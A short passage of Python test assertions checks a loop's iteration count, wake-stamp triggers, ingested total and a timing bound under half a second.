    assert rep_loop["iterations"] == 2
    assert rep_loop["wake_stamp_triggers"] == 1
    assert rep_loop["ingested_total"] == 1
    assert t_sent and elapsed < 0.5
